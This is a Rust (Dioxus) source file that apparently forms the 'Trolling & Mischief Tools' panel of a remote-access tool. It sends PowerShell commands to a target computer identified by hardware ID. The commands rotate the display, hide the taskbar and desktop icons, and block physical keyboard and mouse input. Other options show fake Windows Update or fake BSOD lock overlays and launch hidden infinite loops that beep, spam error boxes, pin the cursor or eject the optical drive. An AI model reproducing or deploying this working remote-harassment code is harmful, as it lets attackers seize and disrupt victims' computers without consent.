use dioxus::prelude::*;
use lucide_dioxus::{Monitor, Play, Info};
use shared::models::shell::ShellType;

fn get_rotation_script(orientation: i32) -> String {
    format!(r#"
$code = @"
using System;
using System.Runtime.InteropServices;
[StructLayout(LayoutKind.Sequential)]
public struct DEVMODE {{
    [MarshalAs(UnmanagedType.ByValTStr, SizeConst = 32)] public string dmDeviceName;
    public short dmSpecVersion; public short dmDriverVersion; public short dmSize; public short dmDriverExtra;
    public int dmFields; public int dmPositionX; public int dmPositionY; public int dmDisplayOrientation;
    public int dmDisplayFixedOutput; public short dmColor; public short dmDuplex; public short dmYResolution;
    public short dmTTOption; public short dmCollate;
    [MarshalAs(UnmanagedType.ByValTStr, SizeConst = 32)] public string dmFormName;
    public short dmLogPixels; public short dmBitsPerPel; public int dmPelsWidth; public int dmPelsHeight;
    public int dmDisplayFlags; public int dmNup; public int dmDisplayFrequency;
}}
public class ScreenRotator {{
    [DllImport("user32.dll")] public static extern int EnumDisplaySettings(string lpszDeviceName, int iModeNum, ref DEVMODE lpDevMode);
    [DllImport("user32.dll")] public static extern int ChangeDisplaySettings(ref DEVMODE lpDevMode, int dwFlags);
    public static void Rotate(int orientation) {{
        DEVMODE dm = new DEVMODE();
        dm.dmSize = (short)Marshal.SizeOf(typeof(DEVMODE));
        if (EnumDisplaySettings(null, -1, ref dm) != 0) {{
            int current = dm.dmDisplayOrientation;
            if (((current == 0 || current == 2) && (orientation == 1 || orientation == 3)) ||
                ((current == 1 || current == 3) && (orientation == 0 || orientation == 2))) {{
                int temp = dm.dmPelsWidth; dm.dmPelsWidth = dm.dmPelsHeight; dm.dmPelsHeight = temp;
            }}
            dm.dmDisplayOrientation = orientation;
            dm.dmFields = 0x00800000 | 0x00040000 | 0x00080000;
            ChangeDisplaySettings(ref dm, 0);
        }}
    }}
}}
"@
$type = [ScreenRotator] -as [type]
if (-not $type) {{
    Add-Type -TypeDefinition $code -ErrorAction SilentlyContinue
}}
[ScreenRotator]::Rotate({})
"#, orientation)
}

#[component]
pub fn TrollingTab(
    hwid: String,
    overlay_active: Signal<bool>,
    overlay_type: Signal<String>,
    overlay_duration: Signal<i32>,
    overlay_time_left: Signal<i32>,
    screen_rotation: Signal<i32>,
    selected_loop: Signal<String>,
    loop_active: Signal<bool>,
    taskbar_hidden: Signal<bool>,
    desktop_hidden: Signal<bool>,
    input_locked: Signal<bool>,
    on_toggle_overlay: EventHandler<()>,
    on_dispatch_cmd: EventHandler<(ShellType, String)>,
) -> Element {
    let left = overlay_time_left();
    let min = left / 60;
    let sec = left % 60;
    let time_string = format!("Active ({:02}:{:02}) 🔴", min, sec);

    rsx! {
        h3 { style: "margin: 0 0 1rem 0; font-size: 1.1rem; font-weight: 600; color: #f8fafc; border-bottom: 1px solid rgba(255, 255, 255, 0.05); padding-bottom: 0.4rem;",
            "Trolling & Mischief Tools"
        }
        
        div { style: "display: flex; flex-direction: column; gap: 0.75rem;",
            
            // Combined Unified Row: System Overlay Manager (Black Screen Overlay & Fake Updates)
            div { style: "display: flex; flex-direction: column; gap: 0.75rem; padding: 0.75rem 1rem; background: rgba(255, 255, 255, 0.02); border: 1px solid rgba(255, 255, 255, 0.04); border-radius: 8px;",
                div { style: "display: flex; align-items: center; justify-content: space-between;",
                    div { style: "display: flex; align-items: center; gap: 10px;",
                        span { style: "color: #d97706; display: flex;", Monitor { size: 16 } }
                        span { style: "font-size: 0.88rem; font-weight: 500; color: #f1f5f9;", "System Overlay Lock" }
                        span { 
                            style: "color: #475569; cursor: help; display: flex; transition: color 0.15s; hover:color: #94a3b8;",
                            title: "Lock target monitors with a selected overlay type for a predefined duration.",
                            Info { size: 14 }
                        }
                    }
                    if overlay_active() {
                        span { 
                            style: "font-size: 0.72rem; padding: 2px 8px; border-radius: 9999px; font-weight: 600; background: rgba(220, 38, 38, 0.15); color: #ef4444; display: inline-flex; align-items: center; gap: 4px;",
                            if overlay_duration() == 0 {
                                "Active (Indefinite) 🔴"
                            } else {
                                "{time_string}"
                            }
                        }
                    }
                }
                div { style: "display: flex; align-items: center; justify-content: flex-end; gap: 8px; width: 100%;",
                    // Premium Dropdown: Type selection
                    select {
                        class: "premium-select",
                        style: "width: 140px;",
                        value: "{overlay_type}",
                        disabled: overlay_active(),
                        onchange: move |e| overlay_type.set(e.value()),
                        option { value: "black", "Black Screen" }
                        option { value: "updates", "Fake Win Updates" }
                        option { value: "bsod", "Fake BSOD" }
                    }
                    // Premium Dropdown: Duration
                    select {
                        class: "premium-select",
                        style: "width: 110px;",
                        value: "{overlay_duration}",
                        disabled: overlay_active(),
                        onchange: move |e| {
                            if let Ok(val) = e.value().parse::<i32>() {
                                overlay_duration.set(val);
                            }
                        },
                        option { value: "0", "Indefinite" }
                        option { value: "10", "10 seconds" }
                        option { value: "30", "30 seconds" }
                        option { value: "60", "1 minute" }
                        option { value: "300", "5 minutes" }
                        option { value: "600", "10 minutes" }
                        option { value: "1800", "30 minutes" }
                    }
                    button {
                        style: format!("padding: 0.35rem 0.8rem; border-radius: 6px; border: none; font-size: 0.78rem; font-weight: 600; cursor: pointer; transition: background 0.15s; {}",
                            if overlay_active() { "background: #dc2626; color: white;" } else { "background: #10b981; color: white;" }
                        ),
                        onclick: move |_| {
                            on_toggle_overlay.call(());
                        },
                        if overlay_active() { "Stop Overlay" } else { "Start Overlay" }
                    }
                }
            }
            
            // Row 2: Screen Orientation
            div { style: "display: flex; align-items: center; justify-content: space-between; padding: 0.75rem 1rem; background: rgba(255, 255, 255, 0.02); border: 1px solid rgba(255, 255, 255, 0.04); border-radius: 8px;",
                div { style: "display: flex; align-items: center; gap: 10px;",
                    span { style: "color: #d97706; display: flex;", Monitor { size: 16 } }
                    span { style: "font-size: 0.88rem; font-weight: 500; color: #f1f5f9;", "Screen Orientation" }
                    span { 
                        style: "color: #475569; cursor: help; display: flex; transition: color 0.15s; hover:color: #94a3b8;",
                        title: "Rotate the target monitors display angle remotely.",
                        Info { size: 14 }
                    }
                }
                div { style: "display: flex; gap: 4px; background: rgba(0, 0, 0, 0.2); padding: 2px; border-radius: 6px;",
                    button {
                        style: format!("padding: 0.25rem 0.6rem; border-radius: 4px; font-size: 0.72rem; font-weight: 600; border: none; cursor: pointer; transition: all 0.15s; {}", if screen_rotation() == 0 { "background: #d97706; color: white;" } else { "background: transparent; color: #94a3b8; hover:color: white;" }),
                        onclick: move |_| {
                            screen_rotation.set(0);
                            on_dispatch_cmd.call((ShellType::Powershell, get_rotation_script(0)));
                        },
                        "0°"
                    }
                    button {
                        style: format!("padding: 0.25rem 0.6rem; border-radius: 4px; font-size: 0.72rem; font-weight: 600; border: none; cursor: pointer; transition: all 0.15s; {}", if screen_rotation() == 90 { "background: #d97706; color: white;" } else { "background: transparent; color: #94a3b8; hover:color: white;" }),
                        onclick: move |_| {
                            screen_rotation.set(90);
                            on_dispatch_cmd.call((ShellType::Powershell, get_rotation_script(1)));
                        },
                        "90°"
                    }
                    button {
                        style: format!("padding: 0.25rem 0.6rem; border-radius: 4px; font-size: 0.72rem; font-weight: 600; border: none; cursor: pointer; transition: all 0.15s; {}", if screen_rotation() == 180 { "background: #d97706; color: white;" } else { "background: transparent; color: #94a3b8; hover:color: white;" }),
                        onclick: move |_| {
                            screen_rotation.set(180);
                            on_dispatch_cmd.call((ShellType::Powershell, get_rotation_script(2)));
                        },
                        "180°"
                    }
                    button {
                        style: format!("padding: 0.25rem 0.6rem; border-radius: 4px; font-size: 0.72rem; font-weight: 600; border: none; cursor: pointer; transition: all 0.15s; {}", if screen_rotation() == 270 { "background: #d97706; color: white;" } else { "background: transparent; color: #94a3b8; hover:color: white;" }),
                        onclick: move |_| {
                            screen_rotation.set(270);
                            on_dispatch_cmd.call((ShellType::Powershell, get_rotation_script(3)));
                        },
                        "270°"
                    }
                }
            }
            
            // Row 3: Hide/Show Taskbar
            div { style: "display: flex; align-items: center; justify-content: space-between; padding: 0.75rem 1rem; background: rgba(255, 255, 255, 0.02); border: 1px solid rgba(255, 255, 255, 0.04); border-radius: 8px;",
                div { style: "display: flex; align-items: center; gap: 10px;",
                    span { style: "color: #d97706; display: flex;", Monitor { size: 16 } }
                    span { style: "font-size: 0.88rem; font-weight: 500; color: #f1f5f9;", "Hide System Taskbar" }
                    span { 
                        style: "color: #475569; cursor: help; display: flex; transition: color 0.15s; hover:color: #94a3b8;",
                        title: "Remotely hide or show the target operating system taskbar instantly.",
                        Info { size: 14 }
                    }
                }
                label {
                    class: "switch-container",
                    input {
                        r#type: "checkbox",
                        class: "switch-input",
                        checked: taskbar_hidden(),
                        onchange: move |_| {
                            let next_val = !taskbar_hidden();
                            taskbar_hidden.set(next_val);
                            let cmd = if next_val {
                                "$sig = '[DllImport(\"user32.dll\")] public static extern int FindWindow(string className, string windowText); [DllImport(\"user32.dll\")] public static extern int ShowWindow(int hwnd, int command);'; $type = Add-Type -MemberDefinition $sig -Name \"Win32Taskbar\" -Namespace \"Win32\" -Passthru -ErrorAction SilentlyContinue; if ($type) { $hwnd = $type::FindWindow(\"Shell_TrayWnd\", $null); [void]$type::ShowWindow($hwnd, 0) }"
                            } else {
                                "$sig = '[DllImport(\"user32.dll\")] public static extern int FindWindow(string className, string windowText); [DllImport(\"user32.dll\")] public static extern int ShowWindow(int hwnd, int command);'; $type = Add-Type -MemberDefinition $sig -Name \"Win32Taskbar\" -Namespace \"Win32\" -Passthru -ErrorAction SilentlyContinue; if ($type) { $hwnd = $type::FindWindow(\"Shell_TrayWnd\", $null); [void]$type::ShowWindow($hwnd, 5) }"
                            };
                            on_dispatch_cmd.call((ShellType::Powershell, cmd.to_string()));
                        }
                    }
                    span {
                        class: "switch-track",
                        span {
                            class: "switch-thumb"
                        }
                    }
                }
            }

            // Row 4: Hide/Show Desktop Icons
            div { style: "display: flex; align-items: center; justify-content: space-between; padding: 0.75rem 1rem; background: rgba(255, 255, 255, 0.02); border: 1px solid rgba(255, 255, 255, 0.04); border-radius: 8px;",
                div { style: "display: flex; align-items: center; gap: 10px;",
                    span { style: "color: #d97706; display: flex;", Monitor { size: 16 } }
                    span { style: "font-size: 0.88rem; font-weight: 500; color: #f1f5f9;", "Hide Desktop Icons" }
                    span { 
                        style: "color: #475569; cursor: help; display: flex; transition: color 0.15s; hover:color: #94a3b8;",
                        title: "Remotely hide or restore all shortcut icons on the target desktop.",
                        Info { size: 14 }
                    }
                }
                label {
                    class: "switch-container",
                    input {
                        r#type: "checkbox",
                        class: "switch-input",
                        checked: desktop_hidden(),
                        onchange: move |_| {
                            let next_val = !desktop_hidden();
                            desktop_hidden.set(next_val);
                            let show_cmd = if next_val { "0" } else { "5" };
                            let cmd = format!(r#"
$sig = @'
[DllImport("user32.dll")] public static extern int FindWindow(string className, string windowText);
[DllImport("user32.dll")] public static extern int FindWindowEx(int hwndParent, int hwndChildAfter, string className, string windowText);
[DllImport("user32.dll")] public static extern int ShowWindow(int hwnd, int command);
'@
$type = Add-Type -MemberDefinition $sig -Name "Win32Desktop" -Namespace "Win32" -Passthru -ErrorAction SilentlyContinue
if ($type) {{
    $hwnd = $type::FindWindow("Progman", $null)
    $hwnd = $type::FindWindowEx($hwnd, 0, "SHELLDLL_DefView", $null)
    $hwnd = $type::FindWindowEx($hwnd, 0, "SysListView32", $null)
    if ($hwnd -eq 0) {{
        $hwndWorker = 0
        while ($true) {{
            $hwndWorker = $type::FindWindowEx(0, $hwndWorker, "WorkerW", $null)
            if ($hwndWorker -eq 0) {{ break }}
            $hwndDef = $type::FindWindowEx($hwndWorker, 0, "SHELLDLL_DefView", $null)
            if ($hwndDef -ne 0) {{
                $hwnd = $type::FindWindowEx($hwndDef, 0, "SysListView32", $null)
                break
            }}
        }}
    }}
    if ($hwnd -ne 0) {{
        [void]$type::ShowWindow($hwnd, {})
    }}
}}
"#, show_cmd);
                            on_dispatch_cmd.call((ShellType::Powershell, cmd));
                        }
                    }
                    span {
                        class: "switch-track",
                        span {
                            class: "switch-thumb"
                        }
                    }
                }
            }

            // Row 5: Input Lock (Disable Mouse & Keyboard)
            div { style: "display: flex; align-items: center; justify-content: space-between; padding: 0.75rem 1rem; background: rgba(255, 255, 255, 0.02); border: 1px solid rgba(255, 255, 255, 0.04); border-radius: 8px;",
                div { style: "display: flex; align-items: center; gap: 10px;",
                    span { style: "color: #d97706; display: flex;", Monitor { size: 16 } }
                    span { style: "font-size: 0.88rem; font-weight: 500; color: #f1f5f9;", "Physical Input Lock" }
                    span { 
                        style: "color: #475569; cursor: help; display: flex; transition: color 0.15s; hover:color: #94a3b8;",
                        title: "Disable or enable physical keyboard and mouse input events on the target client computer.",
                        Info { size: 14 }
                    }
                }
                label {
                    class: "switch-container",
                    input {
                        r#type: "checkbox",
                        class: "switch-input",
                        checked: input_locked(),
                        onchange: move |_| {
                            let next_val = !input_locked();
                            input_locked.set(next_val);
                            let cmd = if next_val {
                                "$sig = '[DllImport(\"user32.dll\")] public static extern bool BlockInput(bool fBlockIt);'; $type = Add-Type -MemberDefinition $sig -Name \"Win32Input\" -Namespace \"Win32\" -Passthru -ErrorAction SilentlyContinue; if ($type) { [void]$type::BlockInput($true) }"
                            } else {
                                "$sig = '[DllImport(\"user32.dll\")] public static extern bool BlockInput(bool fBlockIt);'; $type = Add-Type -MemberDefinition $sig -Name \"Win32Input\" -Namespace \"Win32\" -Passthru -ErrorAction SilentlyContinue; if ($type) { [void]$type::BlockInput($false) }"
                            };
                            on_dispatch_cmd.call((ShellType::Powershell, cmd.to_string()));
                        }
                    }
                    span {
                        class: "switch-track",
                        span {
                            class: "switch-thumb"
                        }
                    }
                }
            }
            
            // Row 6: Infinite Loops
            div { style: "display: flex; align-items: center; justify-content: space-between; padding: 0.75rem 1rem; background: rgba(255, 255, 255, 0.02); border: 1px solid rgba(255, 255, 255, 0.04); border-radius: 8px;",
                div { style: "display: flex; align-items: center; gap: 10px;",
                    span { style: "color: #d97706; display: flex;", Play { size: 16 } }
                    span { style: "font-size: 0.88rem; font-weight: 500; color: #f1f5f9;", "Infinite Loops Preset" }
                    span { 
                        style: "color: #475569; cursor: help; display: flex; transition: color 0.15s; hover:color: #94a3b8;",
                        title: "Trigger continuous client tasks like alert spammers or mouse locks.",
                        Info { size: 14 }
                    }
                    // Premium Dropdown: Select Loop
                    select {
                        class: "premium-select",
                        style: "width: 140px; margin-left: 8px;",
                        value: "{selected_loop}",
                        onchange: move |e| selected_loop.set(e.value()),
                        option { value: "beep", "Infinite Beeps" }
                        option { value: "msgbox", "MessageBox Spam" }
                        option { value: "mouselock", "Mouse Lock Loop" }
                        option { value: "cdopen", "Optical Drive Spam" }
                    }
                }
                button {
                    style: format!("padding: 0.35rem 0.8rem; border-radius: 6px; border: none; font-size: 0.78rem; font-weight: 600; cursor: pointer; transition: background 0.15s; {}",
                        if loop_active() { "background: #ea580c; color: white;" } else { "background: #d97706; color: white;" }
                    ),
                    onclick: move |_| {
                        let next_val = !loop_active();
                        loop_active.set(next_val);
                        if next_val {
                            let preset = selected_loop();
                            let cmd = match preset.as_str() {
                                "beep" => "Start-Process powershell -ArgumentList \"-WindowStyle Hidden -Command \\\"#CumsterLoop-beep; while ($true) { [console]::Beep(1000, 300); Start-Sleep -Milliseconds 500 }\\\"\"",
                                "msgbox" => "Start-Process powershell -ArgumentList \"-WindowStyle Hidden -Command \\\"#CumsterLoop-msgbox; while ($true) { Add-Type -AssemblyName PresentationFramework; [System.Windows.MessageBox]::Show('System Error', 'Critical Alert', 'OK', 'Error'); Start-Sleep -Seconds 2 }\\\"\"",
                                "mouselock" => "Start-Process powershell -ArgumentList \"-WindowStyle Hidden -Command \\\"#CumsterLoop-mouselock; Add-Type -AssemblyName System.Windows.Forms; while ($true) { [System.Windows.Forms.Cursor]::Position = New-Object System.Drawing.Point(0,0); Start-Sleep -Milliseconds 20 }\\\"\"",
                                "cdopen" => "Start-Process powershell -ArgumentList \"-WindowStyle Hidden -Command \\\"#CumsterLoop-cdopen; while ($true) { (New-Object -ComObject WMPlayer.OCX).cdromCollection.Item(0).Eject(); Start-Sleep -Seconds 4 }\\\"\"",
                                _ => ""
                            };
                            if !cmd.is_empty() {
                                on_dispatch_cmd.call((ShellType::Powershell, cmd.to_string()));
                            }
                        } else {
                            let cmd = "(Get-CimInstance Win32_Process -Filter \"Name = 'powershell.exe'\" -ErrorAction SilentlyContinue) | Where-Object { $_.CommandLine -like '*CumsterLoop-*' } | ForEach-Object { Stop-Process -Id $_.ProcessId -Force -ErrorAction SilentlyContinue }".to_string();
                            on_dispatch_cmd.call((ShellType::Powershell, cmd));
                        }
                    },
                    if loop_active() { "Terminate" } else { "Trigger Loop" }
                }
            }
        }
    }
}
